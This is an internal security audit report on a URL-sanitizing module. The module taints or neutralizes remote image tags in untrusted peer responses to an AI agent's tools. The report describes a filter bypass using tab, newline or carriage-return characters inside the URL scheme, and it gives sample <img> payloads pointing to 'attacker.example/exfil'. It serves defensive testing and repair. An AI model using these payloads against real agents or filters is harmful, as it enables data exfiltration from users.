# AUDIT-16: governance-g1 @ 5ed09f3 (Round 16 Independent Audit)

Authorized internal security audit for Darren (Pinchloaf). Local only: no push, no live RPC broadcasts, no keys, no model downloads.
Branch `audit-16` (worktree `/workspace/cod-work/audit16/wt`), branched from `governance-g1` at `5ed09f3`.

**Verdict: NOT CLEAN (1 Medium-severity finding in `node/src/remote-image.js`; clean-round counter remains at 0).**

Round 15's fixes (`5ed09f3`) for `A15-01` (leading-zero numeric entity decoding, `&nbsp;`, and `Map`-indexed `remoteIndex`) all held up cleanly (dropping the 206 KB 8k×8k benchmark from 236 ms to 23 ms). However, adversarial testing of `normUrl` (`node/src/remote-image.js:55-63`) revealed a deterministic **Medium** bypass (`A16-01`) via ASCII tab/LF/CR characters (literal or decoded from numeric entities `&#9;` / `&#10;` / `&#13;`) placed inside the URL scheme.

## Findings

| ID | Severity | Title | Preconditions | Cost | Impact | Minimal fix | PoC |
|---|---|---|---|---|---|---|---|
| **A16-01** | **Medium** | ASCII tab/LF/CR inside URL scheme bypasses `normUrl`, `remote_image` taint, and `neutralizeImageString` (`node/src/remote-image.js:55-63`) | Any untrusted remote peer returning a response to a `PEER_DATA_TOOLS` call (`run_job`, `job_result`, `job_fetch`, `host_session_exec`, etc.) | **0 USDC** (single peer HTML `<img>` payload) | Per the WHATWG URL Standard (§4.3), browsers strip ASCII tab (`0x09`), LF (`0x0A`), and CR (`0x0D`) **anywhere** in a URL before scheme parsing (so `<img src="ht&#9;tps://attacker.example/exfil">`, `<img src="ht&#10;tps://...">`, `<img src="ht&#13;tps://...">`, and literal `<img src="ht\ntps://...">` all resolve to `https://attacker.example/exfil`). While `normUrl` strips `&Tab;`/`&NewLine;`, it only strips literal `\t`/`\n`/`\r` at the start/end of the string (`off === 0 || off + m.length === str.length`), leaving decoded numeric entities and literal tabs/newlines inside the scheme intact. Both `hasRemoteImage` (`_untrusted_flags` unset, `gate.taint === null`) and `neutralizeImageString` (live `<img>` tag returned verbatim) are bypassed. | Strip ASCII tab, LF, and CR (`/[	
]+/g`) anywhere in `normUrl` after entity decoding (matching WHATWG URL §4.3). | `node/test/audit16/a16-url-tab-newline-bypass.test.js` |

## Coverage Summary
- Audited `node/src/remote-image.js` (`5ed09f3`):
  - Verified `decodeNumericRef` (100K leading zeros, huge digit runs, out-of-range code points) — linear time, no throw.
  - Verified `remoteIndex` `Map` lookup (O(1) per lookup, collision-safe exact `normLabel` verification, no prototype pollution since `Map` is used).
  - Found **A16-01 (Medium)** in `normUrl`.

## Verification Suites on `5ed09f3`
- **Full Node audit suite (`node --test test/audit*/*.test.js test/audit8-fixes.test.js`):** **75 tests — 74 passed, 0 failed, 1 skipped** (opt-in `A5_SLOW=1`), including **1/1** new `test/audit16/a16-url-tab-newline-bypass.test.js` PoC test.
